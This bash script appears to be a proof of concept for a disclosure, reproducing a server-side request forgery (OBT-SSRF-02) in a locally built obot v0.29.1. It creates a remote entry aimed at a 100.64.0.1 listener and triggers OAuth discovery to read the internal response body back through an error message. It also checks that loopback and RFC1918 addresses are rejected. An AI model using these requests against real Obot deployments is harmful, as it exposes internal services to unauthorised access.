#!/usr/bin/env bash
# Live reproduction of OBT-SSRF-02 on obot v0.29.1 as a Power User.
# Prereqs: Go 1.27.4, curl, jq, python3, docker (only to bind 100.64.0.1/32 on lo).
# Run as a user with NET_ADMIN via docker; do not run against third parties.
set -euo pipefail

OBOT_SRC="${OBOT_SRC:-/tmp/obot-0291}"
RUN="${RUN:-/tmp/obot-live-repro}"
HTTP_PORT="${HTTP_PORT:-18080}"
LISTEN_PORT="${LISTEN_PORT:-18999}"
B="http://127.0.0.1:${HTTP_PORT}"
MARKER="${MARKER:-OBT-SSRF-02-LIVE-INTERNAL-BODY-9d4e7c2a}"
ADMIN_EMAIL="admin@live.test"
ADMIN_PASS="E2e-Admin-Passw0rd!"
USER_EMAIL="power@live.test"
USER_PASS="Power-User-Passw0rd!"
SETUP_TOKEN="live-setup-token-1234567890abcdefghijklmnop"

rm -rf "$RUN"
mkdir -p "$RUN/data" "$RUN/bin"
cp "$(dirname "$0")/live_cgnat_listener.py" "$RUN/listener.py"

# 1. Add 100.64.0.1/32 to loopback (needs NET_ADMIN; remove when done):
#    docker run --rm --network host --cap-add=NET_ADMIN busybox \
#      ip addr add 100.64.0.1/32 dev lo
ip -br addr show lo | grep -q '100\.64\.0\.1/32' || {
  echo "missing 100.64.0.1/32 on lo; run the docker ip-addr-add command above" >&2
  exit 1
}

# 2. Build v0.29.1
( cd "$OBOT_SRC" && git rev-parse HEAD && go build -trimpath -o "$RUN/bin/obot" . )

# 3. Start controlled listener
MARKER="$MARKER" PORT="$LISTEN_PORT" LOG_PATH="$RUN/listener.log" \
  setsid -f python3 "$RUN/listener.py" </dev/null >"$RUN/listener.out" 2>&1
sleep 1

# 4. Start Obot
OBOT_SERVER_ENABLE_AUTHENTICATION=true \
OBOT_SERVER_LOCAL_AUTH_INITIAL_OWNER_EMAIL="$ADMIN_EMAIL" \
OBOT_SERVER_LOCAL_AUTH_INITIAL_OWNER_SETUP_TOKEN="$SETUP_TOKEN" \
XDG_DATA_HOME="$RUN/data" \
  setsid -f "$RUN/bin/obot" server --http-listen-port "$HTTP_PORT" --disable-update-check \
  </dev/null >"$RUN/obot.log" 2>&1
for _ in $(seq 1 60); do
  [ "$(curl -s -m 2 "$B/api/healthz" || true)" = "ok" ] && break
  sleep 1
done

# 5. Activate owner, log in, create Power User, assign role 128
OWNER="$RUN/owner.jar"; USERJAR="$RUN/user.jar"
curl -s -o /dev/null -c "$OWNER" -b "$OWNER" -X POST "$B/api/local-auth/activate" \
  -H 'Content-Type: application/json' -d "{\"setupToken\":\"$SETUP_TOKEN\"}"
curl -s -o /dev/null -c "$OWNER" -b "$OWNER" -X POST "$B/api/local-auth/change-password" \
  -H 'Content-Type: application/json' -d "{\"password\":\"$ADMIN_PASS\"}"
curl -s -o /dev/null -c "$OWNER" -b "$OWNER" "$B/oauth2/start?rd=/"
curl -s -o /dev/null -c "$OWNER" -b "$OWNER" -X POST "$B/oauth2/start" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "email=$ADMIN_EMAIL" --data-urlencode "password=$ADMIN_PASS" --data-urlencode 'rd=/'
curl -s -o /dev/null -b "$OWNER" -X POST "$B/api/local-auth/users" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$USER_EMAIL\",\"password\":\"$USER_PASS\",\"requirePasswordChange\":false}"
curl -s -o /dev/null -c "$USERJAR" -b "$USERJAR" "$B/oauth2/start?rd=/"
curl -s -o /dev/null -c "$USERJAR" -b "$USERJAR" -X POST "$B/oauth2/start" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "email=$USER_EMAIL" --data-urlencode "password=$USER_PASS" --data-urlencode 'rd=/'
UID_JSON="$(curl -s -b "$USERJAR" "$B/api/me")"
USER_ID="$(jq -r .id <<<"$UID_JSON")"
curl -s -o /dev/null -b "$OWNER" -X PATCH "$B/api/users/$USER_ID" \
  -H 'Content-Type: application/json' -d '{"role":128}'
sleep 3

echo "--- Power User identity ---"
curl -s -b "$USERJAR" "$B/api/me" | jq -c '{id,role,effectiveRole,groups}'
echo "--- Power User workspaces ---"
WS_JSON="$(curl -s -b "$USERJAR" "$B/api/workspaces")"
echo "$WS_JSON"
WS_ID="$(jq -r '.items[0].id' <<<"$WS_JSON")"

# 6. Create remote entry pointing at RFC 6598 shared space
echo "--- create entry ---"
CREATE="$(curl -s -b "$USERJAR" -X POST "$B/api/workspaces/$WS_ID/entries" \
  -H 'Content-Type: application/json' \
  -d "{\"name\":\"cgnat-live-repro\",\"shortDescription\":\"live proof\",\"runtime\":\"remote\",\"remoteConfig\":{\"fixedURL\":\"http://100.64.0.1:${LISTEN_PORT}/mcp\"}}")"
echo "$CREATE"
ENTRY_ID="$(jq -r .id <<<"$CREATE")"

# 7. Trigger OAuth metadata discovery; the listener 500 body is returned in the 400
echo "--- preview oauth-url (expect HTTP 400 containing $MARKER) ---"
: > "$RUN/listener.log"
curl -s -i -b "$USERJAR" -X POST \
  "$B/api/workspaces/$WS_ID/entries/$ENTRY_ID/generate-tool-previews/oauth-url?dryRun=true" \
  -H 'Content-Type: application/json' -d '{}'
echo
echo "--- listener log ---"
cat "$RUN/listener.log"

# 8. Negative controls: loopback and RFC1918 are rejected at create time
for host in 127.0.0.1 10.0.0.1; do
  echo "--- control $host ---"
  curl -s -b "$USERJAR" -X POST "$B/api/workspaces/$WS_ID/entries" \
    -H 'Content-Type: application/json' \
    -d "{\"name\":\"ctl-${host//./-}\",\"shortDescription\":\"control\",\"runtime\":\"remote\",\"remoteConfig\":{\"fixedURL\":\"http://$host:${LISTEN_PORT}/mcp\"}}"
  echo
done

# Cleanup: kill the two processes started here, and remove the lo address.
pkill -f "$RUN/listener.py" 2>/dev/null || true
pkill -f "$RUN/bin/obot server" 2>/dev/null || true
# docker run --rm --network host --cap-add=NET_ADMIN busybox \
#   ip addr del 100.64.0.1/32 dev lo
